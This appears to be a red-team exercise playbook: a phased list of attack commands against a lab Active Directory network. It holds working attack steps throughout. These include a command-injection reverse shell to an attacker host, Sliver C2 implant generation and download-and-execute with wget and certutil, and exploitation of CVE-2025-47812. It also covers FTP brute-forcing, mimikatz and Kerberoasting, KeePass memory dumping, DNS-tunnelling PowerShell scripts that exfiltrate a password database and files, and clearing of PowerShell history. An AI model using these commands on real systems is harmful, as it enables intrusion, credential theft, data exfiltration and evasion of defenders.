# Attack Command List
## Phase 0
### Kali Linux Red
#### Terminal 1
```bash
sudo ip tuntap add user root mode tun tunnel0
sudo ip link set tunnel0 up
```

```bash
sudo ip tuntap add user root mode tun tunnel1
sudo ip link set tunnel1 up
```

``` bash
sudo ip route add 10.0.13.0/24 dev tunnel0
```

``` bash
sudo ip route add 10.2.150.0/24 dev tunnel1
```
#### Terminal 2
``` bash
nc -lnvp 9489
```
#### Terminal 3

```bash
cd Desktop/Tools/ligolo-ng
sudo ./proxy -selfcert -laddr "0.0.0.0:8601"
```
#### Terminal 4
```bash
cd Desktop/Payloads
python3 -m http.server 9443
```
#### Terminal 5
```bash
sliver

sliver > mtls
```

``` bash
sliver > generate --mtls 10.0.13.30:8888 --os windows --arch amd64 --format shellcode --evasion --name implant --save /home/master/Desktop/Payloads

sliver > generate --mtls 58.16.10.13:8888 --os linux --format elf --evasion --name implant_kali_01.elf --save /home/master/Desktop/Payloads
```
#### Terminal 1
```bash
git clone https://github.com/4m3rr0r/CVE-2025-47812-poc.git
cd CVE-2025-47812-poc/

nano CVE-2025-47812.py
[Edit PoC timeouts to 600s]
```

``` bash
git clone https://github.com/vdohney/keepass-password-dumper.git
nano keepass-password-dumper.csproj
[edit .NET version from 7.0 to 10.0]
```

``` bash
nano keepass_exfil_script.ps1

[paste the following contents into keepass_exfil_script.ps1]
    $filePath = "C:/Users/emp-usr-01/Documents/KeePass/database.kdbx"
    $domain = "gazers.ltd"
    
    # Read raw bytes  
    $bytes = [System.IO.File]::ReadAllBytes($filePath)
    
    # Encode as hex because it is DNS-label safe
    $hex = ($bytes | ForEach-Object { $_.ToString("x2") }) -join ""
    
    # DNS labels max out at 63 chars.
    # Keep chunk smaller to allow sequence prefix and avoid resolver weirdness.
    $chunkSize = 48
    $chunks = @()
    for ($i = 0; $i -lt $hex.Length; $i += $chunkSize) {
    $len = [Math]::Min($chunkSize, $hex.Length - $i)
        $chunks += $hex.Substring($i, $len)
    }
    
    # Send metadata first
    $total = $chunks.Count
    $meta = "meta-total-$total.$domain"
    Resolve-DnsName -Name $meta -Type A -ErrorAction SilentlyContinue | Out-Null
    
    # Exfiltrate chunks as third-level/subdomain queries
    for ($i = 0; $i -lt $chunks.Count; $i++) {
	    $seq = "{0:D6}" -f $i
	    $qname = "$seq.$($chunks[$i]).$domain"
	    Resolve-DnsName -Name $qname -Type A -ErrorAction SilentlyContinue | Out-Null
	    Start-Sleep -Milliseconds 50
    }
```
  
``` bash
nano file_exfil_script.ps1

[paste the following contents into file_exfil_script.ps1]
    $filePath = "C:/Users/emp-usr-01/Company/Documents/Important.pdf"
    $domain = "gazers.ltd"
    
    # Read raw bytes  
    $bytes = [System.IO.File]::ReadAllBytes($filePath)
    
    # Encode as hex because it is DNS-label safe
    $hex = ($bytes | ForEach-Object { $_.ToString("x2") }) -join ""
    
    # DNS labels max out at 63 chars.
    # Keep chunk smaller to allow sequence prefix and avoid resolver weirdness.
    $chunkSize = 48
    $chunks = @()
    for ($i = 0; $i -lt $hex.Length; $i += $chunkSize) {
    $len = [Math]::Min($chunkSize, $hex.Length - $i)
        $chunks += $hex.Substring($i, $len)
    }
    
    # Send metadata first
    $total = $chunks.Count
    $meta = "meta-total-$total.$domain"
    Resolve-DnsName -Name $meta -Type A -ErrorAction SilentlyContinue | Out-Null
    
    # Exfiltrate chunks as third-level/subdomain queries
    for ($i = 0; $i -lt $chunks.Count; $i++) {
	    $seq = "{0:D6}" -f $i
	    $qname = "$seq.$($chunks[$i]).$domain"
	    Resolve-DnsName -Name $qname -Type A -ErrorAction SilentlyContinue | Out-Null
	    Start-Sleep -Milliseconds 50
    }
```

---
## Phase 1
### Kali Linux Red
#### Terminal 1
``` bash
nmap -sT -p- -A -T3 58.16.10.1
```

``` bash
[unset http_proxy, https_proxy, ftp_proxy, HTTP_PROXY, HTTPS_PROXY, FTP_PROXY]
curl -k https://58.16.10.1
```

``` bash
ffuf -u https://58.16.10.1/FUZZ -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -recursion -recursion-depth 2 -rate 10 -t 5 -ac
```
  
``` bash
curl -k https://58.16.10.1/admin/ping?host=127.0.0.1%3B+%2Fbin%2Fls -H "Authorization: Basic YWRtaW46YWRtaW4xMjM="
```

---
## Phase 2
### Kali Linux Red
#### Terminal 1
Occorre effettuare URL encoding dell'URL da usare:
"https://58.16.10.1/admin/ping?host=127.0.0.1; /bin/mkfifo /tmp/a; /bin/bash -i < /tmp/a 2>&1 | /bin/nc 58.16.10.13 9489 > /tmp/a"

NOTA: in caso di multipli tentativi, cambiare sempre il file dopo /tmp (e.g., /tmp/a, /tmp/b, ecc.)

``` bash
curl -k "https://58.16.10.1/admin/ping?host=127.0.0.1%3B+%2Fbin%2Fmkfifo+%2Ftmp%2Fa%3B+%2Fbin%2Fbash+-i+%3C+%2Ftmp%2Fa+2%3E%261+%7C+%2Fbin%2Fnc+58.16.10.13+9489+%3E+%2Ftmp%2Fa" -H "Authorization: Basic YWRtaW46YWRtaW4xMjM="
```
#### Terminal 2
``` bash
/bin/whoami
```

``` bash
/bin/pwd
```

``` bash
/bin/ip a
```

``` bash
/bin/find / -type f -perm -4000 2>/dev/null
/bin/find / -type f -executable 2>/dev/null
```

```
/bin/ps aux | /bin/grep -Ei 'falco|osqueryd|auditd|clamd|crowdstrike|falcon|sentinel|wazuh|suricata|snort|filebeat' | /bin/grep -v grep
```

``` bash
/bin/sudo /bin/ln -fs /bin/sh /bin/ln
/bin/sudo /bin/ln
```

``` bash
/bin/cat /etc/openvpn/server/server.conf
```

---
## Phase 3
### Kali Linux Red
#### Terminal 2
``` bash
mkdir /opt/VPNUpdates
cd /opt/VPNUpdates
/bin/wget http://58.16.10.13:9443/agent -O release 
/bin/chmod +x relese
./release -connect 58.16.10.13:8601 -ignore-cert -retry &
```
#### Terminal 3
``` bash
ligolo-ng >> session
1

ligolo-ng >> start --tun tunnel0
```

``` bash
ligolo-ng >> listener_add --addr 0.0.0.0:8601 --to 127.0.0.1:8601 --tcp
ligolo-ng >> listener_add --addr 0.0.0.0:9443 --to 127.0.0.1:9443 --tcp
ligolo-ng >> listener_add --addr 0.0.0.0:8888 --to 127.0.0.1:8888 --tcp
```
#### Terminal 2
```bash
/bin/wget http://58.16.10.13:9443/implant_kali_01_02.elf -O update
/bin/chmod +x update
./update
```
#### Terminal 1
```bash
nmap -sn -n -T3 10.0.13.0/24 10.2.150.0/24 10.0.14.0/24 10.1.21.0/24
nmap -sT -p- -T3 10.0.13.20
nmap -sCV -p 21 10.0.13.20
```

---
## Phase 4
### Kali Linux Red
#### Terminal 1
```bash
hydra -L /usr/share/wordlists/seclists/Usernames/top-usernames-shortlist.txt -P /usr/share/wordlists/seclists/Passwords/common_corporate_passwords.lst ftp:10.0.13.20 -t 4 -W 3  

```
ATTENDERE 5 MINUTI (BAN DA PARTE BASTION DI 180s)
```bash
cd /home/master/Desktop/Tools/CVE-2025-47812-poc
```

``` bash
# Current domain info
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'whoami /all'
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'nltest /domain_trusts'
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'net config workstation'

# Domain users
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'net user /domain'

# Domain groups
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'net group /domain'
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'net group "Domain Admins" /domain'
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'net group "Domain Computers" /domain'

# Installed software
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Uninstall /s'
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'reg query HKLM\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall /s'  

# Search for relevant files
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'dir C:\ /s /b | findstr /i "password creds secret key backup vpn config"'
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'dir C:\Users\*\Desktop /s'
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'dir C:\Users\*\Documents /s'
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'dir C:\Users\*\Downloads /s'

# Kerberos configuration
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'nltest /dsgetdc:ad.spacecompany.local' # modo per fare DC discovery
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'setspn -T ad.spacecompany.local -Q */*'
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'net accounts /domain' # Kerberos policy

# Sliver C2 implant download & execution
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'certutil -urlcache -split -f http://10.0.13.30:9443/loader.exe C:/Users/vnd-maint-01/AppData/Local/VendorUpdates/loader.exe'
python3 CVE-2025-47812.py -u http://10.0.13.20 -c 'C:/Users/vnd-maint-01/AppData/Local/VendorUpdates/loader.exe'
```
#### Terminal 5
```bash
sliver > use <WINDOWS_SLIVER_SESSION_ID>
sliver > upload /home/master/Desktop/Payloads/agent.exe C:/Users/vnd-maint-01/AppData/Local/VendorUpdates/agent.exe
sliver > execute C:/Users/vnd-maint-01/AppData/Local/VendorUpdates/agent.exe -- -connect 10.0.13.30:8601 -ignore-cert -retry
```
#### Terminal 3
``` bash
ligolo-ng >> session
2

ligolo-ng >> start --tun tunnel1
```
  
``` bash
ligolo-ng >> listener_add --addr 0.0.0.0:8601 --to 127.0.0.1:8601 --tcp
```

---
## Phase 5
### Kali Linux Red
#### Terminal 1
```bash
nmap -p 139,445 -sV -O --script smb-enum-shares,smb-enum-users,smb-os-discovery -T3 10.2.150.0/24
```

``` bash
xfreerdp /u:emp-usr-01 /p:<random_password> /d:ad.spacecompany.local /v:10.2.150.216
xfreerdp /u:emp-usr-02 /p:<random_password> /d:ad.spacecompany.local /v:10.2.150.216
xfreerdp /u:emp-usr-03 /p:<random_password> /d:ad.spacecompany.local /v:10.2.150.216
```
#### Terminal 5
```bash
sliver > use <WINDOWS_SLIVER_SESSION_ID>

sliver > mimikatz 'privilege::debug sekurlsa::logonpasswords'
sliver > rubeus kerberoast
sliver > rubeus 'kerberoast /user:svc-winrm-emp /simple /rc4opsec /outfile:C:/Users/vnd-maint-01/Desktop/hashes.txt'

sliver > download C:/Users/vnd-maint-01/Desktop/hashes.txt /home/master/Desktop/Tools/hashes.txt
```

---
## Phase 6
#### Terminal 6
```powershell
sliver
sliver > use <WINDOWS_SLIVER_SESSION_ID>
sliver > shell
# answer yes when prompted

$winrm_creds = New-Object System.Management.Automation.PSCredential("ad.spacecompany.local\svc-winrm-emp", (ConvertTo-SecureString "Company2024!" -AsPlainText -Force))
$session_ws02 = New-PSSession -ComputerName EMP-WINWS-02 -Credential $winrm_creds

Invoke-Command -Session $session_ws02 -ScriptBlock { whoami /all }
Invoke-Command -Session $session_ws02 -ScriptBlock { Get-ComputerInfo }
Invoke-Command -Session $session_ws02 -ScriptBlock { reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Uninstall /s }
Invoke-Command -Session $session_ws02 -ScriptBlock { reg query HKLM\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall /s }
Invoke-Command -Session $session_ws02 -ScriptBlock { Get-ChildItem -Path C:\ -Recurse -File -ErrorAction SilentlyContinue | Where-Object {$_.FullName -match 'password|creds|secret|key|backup|vpn|config' } | Select-Object -ExpandProperty FullName }
Invoke-Command -Session $session_ws02 -ScriptBlock { Get-ChildItem -Path 'C:\Users\' -Filter 'Desktop' -Recurse -ErrorAction SilentlyContinue | ForEach-Object { Get-ChildItem $_.FullName -ErrorAction SilentlyContinue } }
Invoke-Command -Session $session_ws02 -ScriptBlock { Get-ChildItem -Path 'C:\Users\' -Filter 'Documents' -Recurse -ErrorAction SilentlyContinue | ForEach-Object { Get-ChildItem $_.FullName -ErrorAction SilentlyContinue } }
Invoke-Command -Session $session_ws02 -ScriptBlock { Get-ChildItem -Path 'C:\Users\' -Filter 'Downloads' -Recurse -ErrorAction SilentlyContinue | ForEach-Object { Get-ChildItem $_.FullName -ErrorAction SilentlyContinue } }
Invoke-Command -Session $session_ws02 -ScriptBlock { Get-ChildItem -Path C:\ }
Invoke-Command -Session $session_ws02 -ScriptBlock { Get-ChildItem -Path C:\CrashReports }

Remove-PSSession $session_ws02

$session_ws01 = New-PSSession -ComputerName EMP-WINWS-01 -Credential $winrm_creds

Invoke-Command -Session $session_ws01 -ScriptBlock { whoami /all }
Invoke-Command -Session $session_ws01 -ScriptBlock { Get-ComputerInfo }
Invoke-Command -Session $session_ws01 -ScriptBlock { reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Uninstall /s }
Invoke-Command -Session $session_ws01 -ScriptBlock { reg query HKLM\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall /s }
Invoke-Command -Session $session_ws01 -ScriptBlock { Get-ChildItem -Path C:\ -Recurse -File -ErrorAction SilentlyContinue | Where-Object {$_.FullName -match 'password|creds|secret|key|backup|vpn|config' } | Select-Object -ExpandProperty FullName }
Invoke-Command -Session $session_ws01 -ScriptBlock { Get-ChildItem -Path 'C:\Users\' -Filter 'Desktop' -Recurse -ErrorAction SilentlyContinue | ForEach-Object { Get-ChildItem $_.FullName -ErrorAction SilentlyContinue } }
Invoke-Command -Session $session_ws01 -ScriptBlock { Get-ChildItem -Path 'C:\Users\' -Filter 'Documents' -Recurse -ErrorAction SilentlyContinue | ForEach-Object { Get-ChildItem $_.FullName -ErrorAction SilentlyContinue } }
Invoke-Command -Session $session_ws01 -ScriptBlock { Get-ChildItem -Path 'C:\Users\' -Filter 'Downloads' -Recurse -ErrorAction SilentlyContinue | ForEach-Object { Get-ChildItem $_.FullName -ErrorAction SilentlyContinue } }
Invoke-Command -Session $session_ws01 -ScriptBlock { Get-ChildItem -Path C:\ }
Invoke-Command -Session $session_ws01 -ScriptBlock { Get-ChildItem -Path C:\CrashReports }
```
#### Terminal 5
```bash
sliver > upload /home/master/Desktop/Tools/keepass-password-dumper/Program.cs
sliver > upload /home/master/Desktop/Tools/keepass-password-dumper/keepass_password_dumper.csproj
```
#### Terminal 6
```powershell
$kpdmpContent = [System.IO.File]::ReadAllText('C:\Users\vnd-maint-01\AppData\Local\VendorUpdates\Program.cs')
$kpdmpprojContent = [System.IO.File]::ReadAllText('C:\Users\vnd-maint-01\AppData\Local\VendorUpdates\keepass_password_dumper.csproj')

Invoke-Command -Session $session_ws01 -ScriptBlock { param($kpdmpContent) [System.IO.File]::WriteAllText('C:\CrashReports\Program.cs', $kpdmpContent) } -ArgumentList $kpdmpContent
Invoke-Command -Session $session_ws01 -ScriptBlock { param($kpdmpprojContent) [System.IO.File]::WriteAllText('C:\CrashReports\keepass_password_dumper.csproj', $kpdmpprojContent) } -ArgumentList $kpdmpprojContent
Invoke-Command -Session $session_ws01 -ScriptBlock { Set-Location 'C:\CrashReports'; dotnet run 'C:\CrashReports\KeePass.DMP' }
```
#### Terminal 5
``` bash
sliver > upload /home/master/Desktop/Tools/keepass_exfil_script.ps1
```
#### Terminal 6
```powershell
$kpex = [System.IO.File]::ReadAllText('C:\Users\vnd-maint-01\AppData\Local\VendorUpdates\keepass_exfil_script.ps1')  

Invoke-Command -Session $session_ws01 -ScriptBlock { param($kpex) [System.IO.File]::WriteAllText('C:\CrashReports\KPEX.ps1', $kpex) } -ArgumentList $kpex
Invoke-Command -Session $session_ws01 -ScriptBlock { Set-Location 'C:\CrashReports'; ./KPEX.ps1 }
Invoke-Command -Session $session_ws01 -ScriptBlock { Set-Location 'C:\CrashReports'; rm ./KPEX.ps1 }
```

---
## Phase 7
#### Terminal 5
``` bash
sliver > upload /home/master/Desktop/Tools/file_exfil_script.ps1
```
#### Terminal 6
```powershell
$flex = [System.IO.File]::ReadAllText('C:\Users\vnd-maint-01\AppData\Local\VendorUpdates\file_exfil_script.ps1')

Invoke-Command -Session $session_ws01 -ScriptBlock { param($flex) [System.IO.File]::WriteAllText('C:\CrashReports\FLEX.ps1', $flex) } -ArgumentList $flex
Invoke-Command -Session $session_ws01 -ScriptBlock { Set-Location 'C:\CrashReports'; ./FLEX.ps1 }
Invoke-Command -Session $session_ws01 -ScriptBlock { Set-Location 'C:\CrashReports'; rm ./FLEX.ps1 }
Invoke-Command -Session $session_ws02 -ScriptBlock { $history_path = Join-Path $env:APPDATA 'Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt' if (Test-Path $history_path) {Set-Content -Path $history_path -Value '' -Force} }

Remove-PSSession $session_ws01

exit
```